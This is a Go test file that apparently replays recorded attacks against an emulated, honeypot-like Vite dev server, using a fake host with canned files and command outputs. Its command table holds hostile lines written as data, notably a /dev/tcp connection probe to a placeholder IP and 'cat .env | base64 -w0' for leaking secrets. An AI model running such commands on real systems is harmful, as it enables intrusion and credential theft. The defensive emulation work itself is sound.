package vite

import (
	"bufio"
	"bytes"
	"encoding/base64"
	"os"
	"path"
	"path/filepath"
	"regexp"
	"sort"
	"strings"
	"testing"
	"time"
)

// The lab: Vite 7.3.7 on Node 22, `npm run dev -- --host` as uid 1000 in
// /home/azureuser/merchant-dashboard. labHost holds what the recorded server read and ran.

const plugDir = "../../plugins/vite-dev-server"

type labFile struct {
	data     string
	mtime    int64
	readable bool
}

type labHost struct {
	root  string
	files map[string]labFile
	dirs  map[string]bool
	links map[string]string
	cmds  map[string]Exec
	wrote map[string]string
}

func (h *labHost) Root() string             { return h.root }
func (h *labHost) Home() string             { return "/home/azureuser" }
func (h *labHost) User() string             { return "ubuntu" }
func (h *labHost) UID() int                 { return 1000 }
func (h *labHost) Hostname() string         { return "vm" }
func (h *labHost) Kernel() string           { return "6.8.0-1021-azure" }
func (h *labHost) NodeVersion() string      { return "v22.23.5" }
func (h *labHost) PID() int                 { return 4242 }
func (h *labHost) Env() map[string]string   { return map[string]string{"HOME": "/home/azureuser"} }
func (h *labHost) Realpath(p string) string { return h.real(p) }

func (h *labHost) real(p string) string {
	if t, ok := h.links[p]; ok {
		return t
	}
	return p
}

func (h *labHost) Stat(p string) (Info, bool) {
	p = h.real(path.Clean(p))
	if h.dirs[p] {
		return Info{Dir: true, Readable: true}, true
	}
	f, ok := h.files[p]
	if !ok {
		return Info{}, false
	}
	return Info{Size: int64(len(f.data)), Mtime: f.mtime, Readable: f.readable}, true
}

func (h *labHost) Read(p string) (string, error) {
	p = h.real(path.Clean(p))
	if h.dirs[p] {
		return "", ErrIsDir
	}
	f, ok := h.files[p]
	if !ok {
		return "", ErrNoEnt
	}
	if !f.readable {
		return "", ErrAccess
	}
	return f.data, nil
}

func (h *labHost) List(p string) ([]string, error) {
	p = path.Clean(p)
	if !h.dirs[p] {
		return nil, ErrNoEnt
	}
	seen := map[string]bool{}
	for f := range h.files {
		if path.Dir(f) == p {
			seen[path.Base(f)] = true
		}
	}
	for d := range h.dirs {
		if d != "/" && path.Dir(d) == p {
			seen[path.Base(d)] = true
		}
	}
	var out []string
	for n := range seen {
		out = append(out, n)
	}
	sort.Strings(out)
	return out, nil
}

func (h *labHost) Write(p, data string, appendTo bool) error {
	h.wrote[p] = data
	return nil
}

func (h *labHost) Exec(line string) Exec {
	if x, ok := h.cmds[line]; ok {
		return x
	}
	return Exec{Exit: 127}
}

func newLab(t testing.TB) *labHost {
	root := "/home/azureuser/merchant-dashboard"
	h := &labHost{root: root, files: map[string]labFile{}, dirs: map[string]bool{}, links: map[string]string{}, wrote: map[string]string{}}
	mt := map[string]int64{".env": 1797566460314, "vite.config.js": 1797566460304, "eslint.config.js": 1797566394184,
		"README.md": 1797566394184, "index.html": 1797566460312, ".gitignore": 1797566467292, "package-lock.json": 1797566442692,
		"package.json": 1797566433684, "src/index.css": 1797566394185, "src/App.jsx": 1797566460307, "src/App.css": 1797566460308,
		"src/api.js": 1797566460306, "src/main.jsx": 1797566394185, "public/vite.svg": 1797566394185,
		"node_modules/.vite/deps/_metadata.json": 1797567059252, "node_modules/vite/package.json": 1797566442072,
		"node_modules/react/package.json": 1797566441900, ".git/config": 1797566467000}
	read := func(p string) string {
		b, err := os.ReadFile(filepath.Join(plugDir, p))
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	for rel, m := range mt {
		src := "project/" + rel
		if rel == ".env" {
			src = "recordings/lab/env"
		} else if rel == ".git/config" {
			src = "gitdir/config"
		}
		h.files[root+"/"+rel] = labFile{read(src), m, true}
	}
	h.files["/etc/hostname"] = labFile{read("recordings/lab/etc/hostname"), 1797559656384, true}
	h.files["/etc/passwd"] = labFile{read("recordings/lab/etc/passwd"), 1797565435339, true}
	h.files["/etc/group"] = labFile{"root:x:0:\n", 1797567536070, true}
	h.files["/etc/shadow"] = labFile{"root:*:20000:0:99999:7:::\n", 1797565435339, false}
	h.files["/usr/lib/os-release"] = labFile{read("recordings/lab/usr/lib/os-release"), 1788704983000, true}
	h.links["/etc/os-release"] = "/usr/lib/os-release"
	for f := range h.files {
		for d := path.Dir(f); ; d = path.Dir(d) {
			h.dirs[d] = true
			if d == "/" {
				break
			}
		}
	}
	h.dirs[root+"/node_modules"], h.dirs[root+"/.git"], h.dirs["/tmp"] = true, true, true
	env := read("recordings/lab/env")
	h.cmds = map[string]Exec{
		"echo labrea-rce-7q3":        {Stdout: "labrea-rce-7q3\n"},
		"id":                         {Stdout: "uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n"},
		"uname -s; echo second-line": {Stdout: "Linux\nsecond-line\n"},
		"echo labrea-nl-7q3":         {Stdout: "labrea-nl-7q3\n"},
		"false":                      {Exit: 1},
		`printf %s a\"b%23c%3Fd&e`:   {Stdout: `a"b%23c%3Fd`, Exit: 127},
		"cat package.json":           {Stdout: h.files[root+"/package.json"].data},
		"timeout 3 bash -c 'echo > /dev/tcp/192.0.2.1/4444'": {Exit: 1},
		"cat .env | base64 -w0":                              {Stdout: base64.StdEncoding.EncodeToString([]byte(env))},
		"id -u":                                              {Stdout: "1000\n"},
		"id -un":                                             {Stdout: "ubuntu\n"},
		"echo one":                                           {Stdout: "one\n"},
		"echo two":                                           {Stdout: "two\n"},
		"uname -a; id":                                       {Stdout: "Linux vm 6.8.0 #1 SMP x86_64 GNU/Linux\nuid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu)\n"},
		"ls":                                                 {Stdout: "README.md\neslint.config.js\nindex.html\nnode_modules\npackage-lock.json\npackage.json\npublic\nsrc\nvite.config.js\n"},
		"echo x7":                                            {Stdout: "x7\n"},
		"echo hi":                                            {Stdout: "hi\n"},
		"echo labrea-worker-7q3 > /tmp/labrea-worker-7q3.txt": {},
	}
	return h
}

// labSite is the recorded answers of one lab run, keyed as the core keys them.
func labSite(t testing.TB, names map[string]string) map[string]*Recorded {
	site := map[string]*Recorded{}
	for key, name := range names {
		b, err := os.ReadFile(filepath.Join(plugDir, "recordings", name+".resp"))
		if err != nil {
			t.Fatal(err)
		}
		r, err := ParseRecorded(b)
		if err != nil {
			t.Fatal(name, err)
		}
		site[key] = r
	}
	return site
}

var run1 = map[string]string{
	"/index.html": "001-index-html", "/@vite/client": "002-vite-client", "/src/main.jsx": "003-src-main-jsx",
	"/src/App.jsx": "004-src-app-jsx", "/src/api.js": "005-src-api-js", "/src/index.css": "006-src-index-css",
	"/src/App.css": "007-src-app-css", "/@react-refresh": "008-react-refresh", "/node_modules/vite/dist/client/env.mjs": "009-vite-env",
	"/node_modules/.vite/deps/react_jsx-dev-runtime.js?v=98095c38": "010-dep-react-jsx-dev-runtime-js",
	"/node_modules/.vite/deps/react.js?v=98095c38":                 "011-dep-react-js",
	"/node_modules/.vite/deps/react-dom_client.js?v=f52f395c":      "012-dep-react-dom-client-js",
	"/src/App.css#direct": "034-src-app-css-text-css", "/src/App.jsx?raw": "035-src-app-raw", "/vite.config.js": "100-vite-config-js",
}

var run2 = map[string]string{
	"/index.html": "247-dotdot-be", "/src/api.js?raw": "200-src-api-raw", "/src/main.jsx": "201-src-main-t",
	"/src/App.jsx": "202-src-app-import", "/@id/react": "207-id-react", "/src/api.js": "203-fs-root-api-js",
}

func siteKeys(m map[string]string) []string {
	var out []string
	for k := range m {
		if !strings.Contains(k, "#") {
			out = append(out, k)
		}
	}
	sort.Strings(out)
	return out
}

var dateRE = regexp.MustCompile(`Date: [A-Za-z]{3}, \d\d [A-Za-z]{3} \d{4} \d\d:\d\d:\d\d GMT`)
var indexRE = regexp.MustCompile(`Promise\.all \(index \d\)`)

func normalize(b []byte) string {
	s := dateRE.ReplaceAllString(string(b), "Date: X")
	s = indexRE.ReplaceAllString(s, "Promise.all (index N)")
	return s
}

// known lists recordings the emulation does not reproduce, with the reason.
var known = map[string]string{
	"060-glob-rce-special-chars": "both evaluations fail; Vite reports whichever finished rollup's native parse first (index 1 here), the emulation reports the first",
	"068-glob-obfuscated":        "by policy an obfuscated payload (computed names, string building) is answered as an options value that threw",
}

func TestReplay(t *testing.T) {
	files, _ := filepath.Glob(filepath.Join(plugDir, "recordings", "*.req"))
	sort.Strings(files)
	var h *labHost
	var st State
	var front *Front
	now := time.Date(2026, 12, 18, 4, 11, 7, 0, time.UTC)
	batch := ""
	for _, f := range files {
		name := strings.TrimSuffix(filepath.Base(f), ".req")
		b := "rec2"
		if name >= "200" {
			b = "rec3"
		}
		if b != batch {
			batch, h, st = b, newLab(t), State{}
			m := run1
			tok := "Z4qttZabxw0G"
			if b == "rec3" {
				m = run2
			}
			front = &Front{Token: tok, Site: labSite(t, m),
				Config: Config{Root: h.root, Site: siteKeys(m), Deps: map[string]string{"react": "/node_modules/.vite/deps/react.js?v=f32bd9fa"}}}
			front.Serve = func(r Request) Response { return Serve(h, r) }
		}
		if name == "300-after-crash" {
			continue
		}
		req, _ := os.ReadFile(f)
		want, _ := os.ReadFile(strings.TrimSuffix(f, ".req") + ".resp")
		want = regexp.MustCompile(`(?m)\n?\[(no further bytes|\[Errno)[^\n]*\]\n?$`).ReplaceAll(want, nil)
		var got bytes.Buffer
		br := bufio.NewReader(bytes.NewReader(req))
		for {
			r, err := ReadRequest(br)
			if err == ErrTooLarge {
				got.WriteString(TooLarge)
				break
			}
			if err == ErrBad {
				got.WriteString(BadRequest)
				break
			}
			if err != nil {
				break
			}
			rep := front.Handle(r, &st, now)
			got.Write(rep.Out)
			if rep.Close || rep.WS != "" || rep.Crash {
				break
			}
		}
		if normalize(got.Bytes()) != normalize(want) {
			if why, ok := known[name]; ok {
				t.Logf("%s: known difference: %s", name, why)
				continue
			}
			g, w := normalize(got.Bytes()), normalize(want)
			i := 0
			for i < len(g) && i < len(w) && g[i] == w[i] {
				i++
			}
			lo := max(0, i-200)
			if d := os.Getenv("VITE_DUMP"); d != "" { // a folder for the whole answers
				os.WriteFile(filepath.Join(d, "got-"+name), []byte(g), 0o644)
				os.WriteFile(filepath.Join(d, "want-"+name), []byte(w), 0o644)
			}
			t.Errorf("%s differs at %d:\n got: %q\nwant: %q", name, i, g[lo:min(len(g), i+300)], w[lo:min(len(w), i+300)])
		}
	}
}
